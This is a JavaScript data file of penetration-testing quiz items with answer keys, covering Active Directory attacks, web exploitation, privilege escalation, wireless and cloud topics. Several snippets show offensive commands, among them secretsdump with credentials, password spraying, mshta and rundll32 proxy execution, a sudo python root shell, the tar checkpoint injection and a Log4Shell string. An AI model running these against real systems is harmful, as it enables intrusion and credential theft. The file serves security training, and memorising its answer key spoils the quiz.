        "To publish the client's internal IP addresses publicly",
        "To waive the Non-Disclosure Agreement"
      ],
      answerIndex: 0,
      explanation: "An attestation letter summarizes scope, dates, and testing completion for third-party compliance without leaking sensitive vulnerabilities."
    },
                                                                   {
      id: "pen-259",
      domain: "Reconnaissance & Enumeration",
      type: "recall",
      prompt: "Type the default TCP port number used by Kerberos authentication in Active Directory environments:",
      answers: ["88"],
      explanation: "TCP/UDP port 88 is the Kerberos KDC port used for TGT and TGS ticket exchanges."
    },
    {
      id: "pen-260",
      domain: "Reconnaissance & Enumeration",
      type: "recall",
      prompt: "Type the Nmap flag used to save scan results in XML format (-oX):",
      answers: ["-oX"],
      explanation: "-oX outputs structured XML scan data for importing into Metasploit, Faraday, or GoWitness."
    },
    {
      id: "pen-261",
      domain: "Reconnaissance & Enumeration",
      type: "mc",
      prompt: "Review the GoWitness command below. What does this tool automate across hundreds of discovered URLs?",
      snippet: "gowitness file -f live_urls.txt",
      options: [
        "Captures headless browser screenshots and HTTP headers of live web apps to spot admin panels fast",
        "Cracks NTLM password hashes using GPU rules",
        "Poisons local LLMNR broadcasts on a switched network",
        "Deauthenticates wireless clients on 5 GHz channels"
      ],
      answerIndex: 0,
      explanation: "GoWitness and EyeWitness take automated screenshots of discovered web services to visually triage targets fast."
    },
    {
      id: "pen-262",
      domain: "Reconnaissance & Enumeration",
      type: "mc",
      prompt: "Which command-line utility queries WHOIS registration databases to identify registrars, name servers, and netblocks?",
      snippet: "whois example.com",
      options: [
        "whois",
        "responder",
        "aircrack-ng",
        "hashcat"
      ],
      answerIndex: 0,
      explanation: "whois retrieves domain ownership metadata, authoritative DNS servers, and netblock details passively."
    },
    {
      id: "pen-263",
      domain: "Network & Active Directory Attacks",
      type: "mc",
      prompt: "Which Active Directory persistence technique modifies AdminSDHolder ACLs so SDProp re-applies attacker FullControl rights hourly?",
      options: [
        "AdminSDHolder ACL Persistence",
        "DNS Cache Poisoning",
        "DHCP Starvation",
        "ARP Spoofing"
      ],
      answerIndex: 0,
      explanation: "SDProp resets protected group ACLs to match AdminSDHolder every 60 minutes, quietly restoring backdoor rights."
    },
    {
      id: "pen-264",
      domain: "Network & Active Directory Attacks",
      type: "mc",
      prompt: "Which AD misconfiguration lets users in PrincipalsAllowedToRetrieveManagedPassword extract a gMSA account's NTLM hash?",
      options: [
        "Over-Permissive gMSA Password Read Access",
        "VLAN Double Tagging",
        "STP Root Bridge Takeover",
        "BGP Route Hijacking"
      ],
      answerIndex: 0,
      explanation: "Authorized principals can query msDS-ManagedPassword over LDAPS (using gMSADumper) to recover the gMSA NT hash."
    },
    {
      id: "pen-265",
      domain: "Web Application Exploitation",
      type: "mc",
      prompt: "Which vulnerability occurs when user input dynamically builds a file path for PHP include() or require() without sanitization?",
      options: [
        "Local / Remote File Inclusion (LFI / RFI)",
        "Clickjacking",
        "Cross-Site Request Forgery",
        "Subdomain Takeover"
      ],
      answerIndex: 0,
      explanation: "File inclusion vulnerabilities allow attackers to read local config files or execute uploaded/remote PHP scripts."
    },
    {
      id: "pen-266",
      domain: "Web Application Exploitation",
      type: "mc",
      prompt: "Review the command below. Testing one common password across thousands of accounts simultaneously to avoid lockouts is called:",
      snippet: "nxc smb 10.10.20.10 -u users.txt -p Spring2026 --continue-on-success",
      options: [
        "Password Spraying",
        "Credential Stuffing",
        "SQL UNION Injection",
        "XML External Entity Injection"
      ],
      answerIndex: 0,
      explanation: "Password spraying tries one common password across many usernames at once, staying below account lockout thresholds."
    },
    {
      id: "pen-267",
      domain: "Post-Exploitation & Privilege Escalation",
      type: "mc",
      prompt: "On Linux, which tool converts a passphrase-protected SSH private key (id_rsa) into a hash format for John the Ripper?",
      snippet: "ssh2john id_rsa > id_rsa.hash && john --wordlist=rockyou.txt id_rsa.hash",
      options: [
        "ssh2john",
        "airmon-ng",
        "gobuster",
        "nikto"
      ],
      answerIndex: 0,
      explanation: "ssh2john extracts cipher metadata from encrypted SSH private keys so John can crack the passphrase offline."
    },
    {
      id: "pen-268",
      domain: "Post-Exploitation & Privilege Escalation",
      type: "mc",
      prompt: "On Windows, which native LOLBin executes remote HTML Applications (.hta) or scriptlets directly in memory over HTTP/SMB?",
      snippet: "mshta.exe http://10.10.14",
      options: [
        "mshta.exe",
        "notepad.exe",
        "taskmgr.exe",
        "osk.exe"
      ],
      answerIndex: 0,
      explanation: "mshta.exe executes Microsoft HTML Applications containing VBScript or JScript payloads directly from remote URLs."
    },
    {
      id: "pen-269",
      domain: "Tools & Command Recognition",
      type: "mc",
      prompt: "Review the impacket-secretsdump command below. What credentials does it extract remotely with local admin rights?",
      snippet: "impacket-secretsdump corp.local/Administrator:Password123@10.10.20.15",
      options: [
        "Local SAM hashes, LSA secrets, and cached domain credentials (DCC2) over SMB/RPC",
        "Wireless WPA2 PMKID handshakes",
        "Public WHOIS registrar records",
        "Linux /etc/shadow SHA-512 hashes"
      ],
      answerIndex: 0,
      explanation: "secretsdump.py extracts SAM NTLM hashes, LSA secrets, and cached domain logons remotely without dropping binaries."
    },
    {
      id: "pen-270",
      domain: "Wireless & Mobile Attacks",
      type: "mc",
      prompt: "Which wireless attack spins up a rogue RADIUS server (hostapd-wpe) with the corporate SSID to capture MSCHAPv2 hashes?",
      options: [
        "Evil Twin Enterprise / Rogue RADIUS Downgrade Attack",
        "Bluetooth Bluejacking",
        "WPS Push-Button Spoofing",
        "NFC Card Cloning"
      ],
      answerIndex: 0,
      explanation: "Rogue RADIUS servers impersonate 802.1X enterprise APs to capture PEAP-MSCHAPv2 challenge-response hashes."
    },
    {
      id: "pen-271",
      domain: "Cloud & Container Security",
      type: "mc",
      prompt: "A tester finds plaintext RDS database passwords inside an AWS Lambda function's environment variables. What fix should be recommended?",
      options: [
        "Store secrets in AWS Secrets Manager or SSM Parameter Store with KMS encryption and scoped IAM roles",
        "Hardcode the passwords directly into the Python source file",
        "Make the Lambda function URL publicly unauthenticated",
        "Disable AWS CloudTrail logging"
      ],
      answerIndex: 0,
      explanation: "Secrets should sit in AWS Secrets Manager or SSM Parameter Store rather than plaintext Lambda environment variables."
    },
    {
      id: "pen-272",
      domain: "Engagement Management",
      type: "mc",
      prompt: "Which attack simulation tests an organization's ability to detect and respond to a covert, goal-oriented adversary without prior warning?",
      options: [
        "Red Team Engagement",
        "Automated Vulnerability Scan Only",
        "Compliance Policy Checklist",
        "Passive DNS Lookup"
      ],
      answerIndex: 0,
      explanation: "Red team operations emulate stealthy threat actors to measure real-world SOC detection and response."
    },
    {
      id: "pen-273",
      domain: "Reporting & Cleanup",
      type: "mc",
      prompt: "Why should testers obtain written sign-off from the client confirming all test artifacts and temporary accounts were removed?",
      options: [
        "To establish mutual accountability that the environment was returned to its clean baseline state before closeout",
        "To hide any systems that crashed during testing",
        "To extend the testing window indefinitely without authorization",
        "To waive CVSS severity ratings"
      ],
      answerIndex: 0,
      explanation: "Documented cleanup verification confirms zero residual backdoors or test artifacts remain on client systems."
    },
                                                                  {
      id: "pen-274",
      domain: "Reconnaissance & Enumeration",
      type: "recall",
      prompt: "Type the default TCP port number used by Oracle TNS Listener, frequently probed with odat for default SIDs and weak credentials:",
      answers: ["1521"],
      explanation: "TCP port 1521 is the default Oracle Database TNS Listener port."
    },
    {
      id: "pen-275",
      domain: "Reconnaissance & Enumeration",
      type: "recall",
      prompt: "Type the Nmap flag used to save scan results in grepable format (-oG) for quick parsing with grep, awk, and cut:",
      answers: ["-oG"],
      explanation: "-oG formats each host's open ports on a single line for fast command-line parsing."
    },
    {
      id: "pen-276",
      domain: "Reconnaissance & Enumeration",
      type: "mc",
      prompt: "Review the nuclei command below. What does Nuclei use to rapidly test thousands of web targets for known CVEs and misconfigurations?",
      snippet: "nuclei -l live_hosts.txt -t cves/ -severity critical,high",
      options: [
        "YAML-based detection templates matching specific HTTP responses, headers, and exploit signatures",
        "Offline rainbow table lookups against NTLM hashes",
        "Wireless 802.11 deauthentication injection",
        "Local Windows registry hive parsing"
      ],
      answerIndex: 0,
      explanation: "Nuclei executes community-maintained YAML templates to verify CVEs, exposed panels, and misconfigurations with minimal false positives."
    },
    {
      id: "pen-277",
      domain: "Reconnaissance & Enumeration",
      type: "mc",
      prompt: "Which tool connects to an exposed Redis server (TCP 6379) without authentication, allowing an attacker to write an SSH authorized_keys file or cron job onto the Linux host?",
      snippet: "redis-cli -h 10.10.20.45 CONFIG SET dir /root/.ssh/",
      options: [
        "redis-cli",
        "aircrack-ng",
        "responder",
        "john"
      ],
      answerIndex: 0,
      explanation: "Unauthenticated Redis instances allow changing the database save directory and filename to write SSH keys or web shells."
    },
    {
      id: "pen-278",
      domain: "Network & Active Directory Attacks",
      type: "mc",
      prompt: "Which Active Directory attack abuses an orphaned or writable Group Policy Object (GPO) linked to a high-privilege OU to push a malicious scheduled task onto domain computers?",
      options: [
        "GPO Abuse (SharpGPOAbuse / pyGPOAbuse)",
        "DNS Cache Poisoning",
        "ARP Table Exhaustion",
        "Bluetooth Bluejacking"
      ],
      answerIndex: 0,
      explanation: "Write access to a GPO lets attackers inject immediate scheduled tasks or local admin additions across all linked OUs."
    },
    {
      id: "pen-279",
      domain: "Network & Active Directory Attacks",
      type: "mc",
      prompt: "Which SMB vulnerability (MS17-010) targets legacy SMBv1 servers to achieve unauthenticated remote kernel code execution as NT AUTHORITY\\SYSTEM?",
      options: [
        "EternalBlue",
        "BlueKeep",
        "Heartbleed",
        "Shellshock"
      ],
      answerIndex: 0,
      explanation: "EternalBlue exploits a buffer overflow in Microsoft's SMBv1 protocol on TCP port 445."
    },
    {
      id: "pen-280",
      domain: "Web Application Exploitation",
      type: "mc",
      prompt: "Which web vulnerability occurs when an application uses a flawed regular expression to validate user input, allowing a crafted string to cause catastrophic backtracking and CPU exhaustion?",
      options: [
        "Regular Expression Denial of Service (ReDoS)",
        "Stored Cross-Site Scripting",
        "Cross-Site Request Forgery",
        "Subdomain Takeover"
      ],
      answerIndex: 0,
      explanation: "ReDoS exploits exponential regex backtracking on poorly written patterns to hang web worker threads."
    },
    {
      id: "pen-281",
      domain: "Web Application Exploitation",
      type: "mc",
      prompt: "Review the HTTP header below. Which security header restricts which domains can load scripts, styles, and frames to mitigate Cross-Site Scripting (XSS) and clickjacking?",
      snippet: "Content-Security-Policy: default-src self; frame-ancestors none",
      options: [
        "Content-Security-Policy (CSP)",
        "X-Powered-By",
        "Server",
        "ETag"
      ],
      answerIndex: 0,
      explanation: "CSP enforces strict allowlists for script execution sources and iframe embedding."
    },
    {
      id: "pen-282",
      domain: "Post-Exploitation & Privilege Escalation",
      type: "mc",
      prompt: "On Linux, a tester runs sudo -l and sees (ALL) NOPASSWD: /usr/bin/python3. How does the tester immediately spawn a root shell?",
      options: [
        "Run sudo python3 -c import os; os.system(/bin/bash)",
        "Run chmod 444 /etc/hosts",
        "Flush DNS cache with resolvectl flush-caches",
        "Inspect listening ports with ss -tuln"
      ],
      answerIndex: 0,
      explanation: "Scripting interpreters like python3, perl, and ruby execute arbitrary OS shells directly when permitted via sudo."
    },
    {
      id: "pen-283",
      domain: "Post-Exploitation & Privilege Escalation",
      type: "mc",
      prompt: "On Windows, which native LOLBin executes signed or unsigned DLL entry points and is frequently used to run malicious COM scriptlets over HTTP?",
      snippet: "rundll32.exe javascript:..\\mshtml,RunHTMLApplication",
      options: [
        "rundll32.exe",
        "notepad.exe",
        "mspaint.exe",
        "charmap.exe"
      ],
      answerIndex: 0,
      explanation: "rundll32.exe loads and runs DLL functions natively and is commonly leveraged for proxy execution."
    },
    {
      id: "pen-284",
      domain: "Tools & Command Recognition",
      type: "mc",
      prompt: "Review the bloodhound-python command below. What does the -c All flag instruct the collector to gather from Active Directory?",
      snippet: "bloodhound-python -u j.doe -p Winter2026 -ns 10.10.20.10 -d corp.local -c All",
      options: [
        "Collect all AD graph data including users, groups, computers, GPOs, ACLs, trusts, and active sessions",
        "Crack all NTLM hashes using GPU acceleration",
        "Capture wireless WPA2 4-way handshakes",
        "Scan all 65,535 UDP ports"
      ],
      answerIndex: 0,
      explanation: "-c All gathers complete Active Directory relationship data from Linux for import into BloodHound."
    },
    {
      id: "pen-285",
      domain: "Wireless & Mobile Attacks",
      type: "mc",
      prompt: "Which wireless tool automatically captures PMKIDs and WPA2 4-way handshakes across channels without needing manual aireplay-ng deauth commands?",
      snippet: "hcxdumptool -i wlan0mon -o capture.pcapng --active_beacon",
      options: [
        "hcxdumptool",
        "sqlmap",
        "nikto",
        "enum4linux"
      ],
      answerIndex: 0,
      explanation: "hcxdumptool captures PMKID and EAPOL frames efficiently, converting them with hcxpcapngtool for Hashcat -m 22000."
    },
    {
      id: "pen-286",
      domain: "Cloud & Container Security",
      type: "mc",
      prompt: "During an AWS assessment, a tester finds an S3 bucket policy with Principal: * and Effect: Allow on Action: s3:PutObject. What risk does this create?",
      options: [
        "Any unauthenticated internet user can upload arbitrary files or overwrite objects inside the bucket",
        "Only the AWS root user can read the bucket",
        "All EC2 instances in the VPC are automatically terminated",
        "Outbound DNS queries are blocked"
      ],
      answerIndex: 0,
      explanation: "Public s3:PutObject permissions allow attackers to upload malicious payloads or overwrite legitimate files hosted from the bucket."
    },
    {
      id: "pen-287",
      domain: "Engagement Management",
      type: "mc",
      prompt: "Which vulnerability classification framework assigns standardized identifiers (such as CVE-2024-3094) to publicly disclosed security flaws across software vendors?",
      options: [
        "CVE (Common Vulnerabilities and Exposures)",
        "BGP (Border Gateway Protocol)",
        "DHCP (Dynamic Host Configuration Protocol)",
        "STP (Spanning Tree Protocol)"
      ],
      answerIndex: 0,
      explanation: "CVE IDs provide universal cross-tool tracking for publicly disclosed vulnerabilities."
    },
    {
      id: "pen-288",
      domain: "Reporting & Cleanup",
      type: "mc",
      prompt: "Why should a penetration test report avoid including unredacted plaintext passwords or full credit card numbers discovered during testing?",
      options: [
        "To prevent the report document itself from becoming a high-risk data exposure if forwarded or stored outside secure channels",
        "Because passwords cannot be typed into PDF files",
        "To prevent the client from verifying which accounts were compromised",
        "Because CVSS requires redacting all IP addresses"
      ],
      answerIndex: 0,
      explanation: "Masking sensitive secrets (e.g., S****26!) proves compromise safely without creating a secondary credential leak."
    },
                                                                  {
      id: "pen-289",
      domain: "Reconnaissance & Enumeration",
      type: "recall",
      prompt: "Type the default TCP port number used by RDP over TLS/NLA (Remote Desktop Protocol), often scanned for open external exposure:",
      answers: ["3389"],
      explanation: "TCP port 3389 is the default RDP port; external exposure is a top initial access vector via brute force or credential stuffing."
    },
    {
      id: "pen-290",
      domain: "Reconnaissance & Enumeration",
      type: "recall",
      prompt: "Type the Nmap flag used to set custom source port numbers (--source-port 53) to bypass naive stateless firewall rules:",
      answers: ["--source-port"],
      explanation: "--source-port (or -g) spoofs source ports like 53 or 88 to slip past stateless packet filters."
    },
    {
      id: "pen-291",
      domain: "Reconnaissance & Enumeration",
      type: "mc",
      prompt: "Review the enum4linux-ng command below. Which protocol suite is queried to pull domain users, password complexity rules, and SMB shares?",
      snippet: "enum4linux-ng -A 10.10.20.10",
      options: [
        "SMB / MSRPC / NetBIOS",
        "BGP / OSPF",
        "802.11 WPA3 SAE",
        "IMAP / POP3"
      ],
      answerIndex: 0,
      explanation: "enum4linux-ng queries SMB and RPC endpoints to extract Windows/Samba user lists, shares, and password policies."
    },
    {
      id: "pen-292",
      domain: "Network & Active Directory Attacks",
      type: "mc",
      prompt: "Which Active Directory attack abuses a compromised user with GenericAll over a Domain Controller computer object or domain root to grant themselves DS-Replication-Get-Changes-All and run DCSync?",
      options: [
        "ACL-to-DCSync Privilege Escalation",
        "ARP Cache Poisoning",
        "DHCP Starvation",
        "Bluetooth Bluejacking"
      ],
      answerIndex: 0,
      explanation: "Holding GenericAll or WriteDACL on the domain object allows adding DCSync replication ACEs and dumping all domain hashes."
    },
    {
      id: "pen-293",
      domain: "Network & Active Directory Attacks",
      type: "mc",
      prompt: "Which Windows vulnerability (CVE-2020-1472) exploits a cryptographic flaw in Netlogon AES-CFB8 initialization vectors to reset a Domain Controller computer account password to empty in seconds?",
      options: [
        "Zerologon",
        "Heartbleed",
        "Shellshock",
        "POODLE"
      ],
      answerIndex: 0,
      explanation: "Zerologon abuses all-zero initialization vectors in Netlogon authentication to set a DC machine password to blank."
    },
    {
      id: "pen-294",
      domain: "Web Application Exploitation",
      type: "mc",
      prompt: "Which web vulnerability occurs when an application includes a vulnerable third-party JavaScript library or server dependency (such as Log4j JNDI lookup ${jndi:ldap://...}) allowing remote code execution?",
      options: [
        "Vulnerable / Outdated Component Exploitation (Log4Shell)",
        "Clickjacking",
        "Open Redirect",
        "Directory Listing"
      ],
      answerIndex: 0,
      explanation: "Log4Shell (CVE-2021-44228) triggers remote JNDI lookups when untrusted strings are logged by vulnerable Log4j versions."
    },
    {
      id: "pen-295",
      domain: "Web Application Exploitation",
      type: "mc",
      prompt: "Which attack automates credential pairs leaked from external breaches against a target login portal using tools like Burp Intruder or Hydra?",
      options: [
        "Credential Stuffing",
        "Password Spraying",
        "SQL UNION Injection",
        "ARP Spoofing"
      ],
      answerIndex: 0,
      explanation: "Credential stuffing tests known username-password pairs from prior breaches against other websites where users reuse passwords."
    },
    {
      id: "pen-296",
      domain: "Post-Exploitation & Privilege Escalation",
      type: "mc",
      prompt: "On a compromised Linux host, a tester finds a root-owned cron job executing a wildcard command inside a writable directory: tar -czf /backup/out.tar.gz * inside /var/www/uploads. What escalation vector applies?",
      options: [
        "Tar Wildcard Checkpoint Argument Injection (--checkpoint=1 --checkpoint-action=exec=sh shell.sh)",
        "DNS Zone Transfer",
        "WPA2 PMKID Cracking",
        "BGP Route Flap"
      ],
      answerIndex: 0,
      explanation: "Shell wildcard expansion (*) passes filenames starting with --checkpoint as command-line flags directly to tar."
    },
    {
      id: "pen-297",
      domain: "Post-Exploitation & Privilege Escalation",
      type: "mc",
      prompt: "On Windows, which LOLBin utility executes signed PowerShell/C# assemblies or bypasses application allowlisting via MSBuild XML project files?",
      snippet: "C:\\Windows\\Microsoft.NET\\Framework64\\v4.0.30319\\MSBuild.exe payload.csproj",
      options: [
        "MSBuild.exe",
        "calc.exe",
        "notepad.exe",
        "snippingtool.exe"
      ],
      answerIndex: 0,
      explanation: "MSBuild.exe compiles and executes inline C# tasks inside XML project files natively on Windows systems with .NET installed."
    },
    {
      id: "pen-298",
      domain: "Tools & Command Recognition",
      type: "mc",
      prompt: "Review the hashcat command below. What does -m 22000 instruct Hashcat to crack?",
      snippet: "hashcat -m 22000 wifi_capture.hc22000 rockyou.txt",
      options: [
        "WPA / WPA2 PMKID and EAPOL 4-way handshake hashes",
        "Windows NTLM hashes",
        "Kerberos TGS-REP tickets",
        "Linux SHA-512 shadow hashes"
      ],
      answerIndex: 0,
      explanation: "Hashcat mode 22000 is the unified WPA-PBKDF2-PMKID+EAPOL format produced by hcxpcapngtool."
    },
    {
      id: "pen-299",
      domain: "Cloud & Container Security",
      type: "mc",
      prompt: "During a cloud assessment, a tester gains access to an Azure VM with a Managed Identity enabled and queries http://169.254.169 with header Metadata: true. What does this return?",
      options: [
        "An OAuth2 bearer access token scoped to the VM's Azure AD Managed Identity permissions",
        "The plaintext Wi-Fi password of the nearest office",
        "The local Linux /etc/shadow file",
        "All public WHOIS records for microsoft.com"
      ],
      answerIndex: 0,
      explanation: "Azure IMDS issues OAuth2 tokens for attached Managed Identities when queried with the Metadata: true header."
    },
    {
      id: "pen-300",
      domain: "Engagement Management",
      type: "mc",
      prompt: "Which metric in CVSS v3.1/v4.0 distinguishes whether exploiting a vulnerability in one component (such as a container or hypervisor) allows the attacker to impact resources beyond its security authority?",
      options: [
        "Scope (Unchanged vs. Changed)",
        "User Interaction (None vs. Required)",
        "Attack Vector (Network vs. Physical)",
        "Integrity Impact (High vs. Low)"
      ],
      answerIndex: 0,
      explanation: "CVSS Scope captures whether an exploit crosses a security boundary—such as a VM escape or XSS executing inside a victim's browser."
    },
     { id: "pen-rec-d1", domain: "Engagement Management", type: "recall", prompt: "Type the three-letter acronym for the contract defining penetration test deliverables, timelines, and scope.", answers: ["sow"], explanation: "A Statement of Work (SoW) defines exact testing scope, deliverables, schedules, and costs." },
    { id: "pen-rec-d3", domain: "Vulnerability Discovery and Analysis", type: "recall", prompt: "Type the four-letter acronym for application testing that inspects source code without running the program.", answers: ["sast"], explanation: "SAST (Static Application Security Testing) analyzes source code or binaries at rest for flaws." },
    { id: "pen-rec-d4", domain: "Attacks and Exploits", type: "recall", prompt: "Type the three-letter acronym for a web vulnerability allowing attackers to read arbitrary local files on a server.", answers: ["lfi"], explanation: "LFI (Local File Inclusion) exploits improper path validation to read local system files." },
    { id: "pen-rec-d5", domain: "Post-exploitation and Lateral Movement", type: "recall", prompt: "Type the five-letter acronym for the Windows remote management protocol commonly used over ports 5985/5986.", answers: ["winrm"], explanation: "WinRM (Windows Remote Management) enables remote command execution and lateral movement over HTTP/HTTPS." }
                                                                 

  ]
};
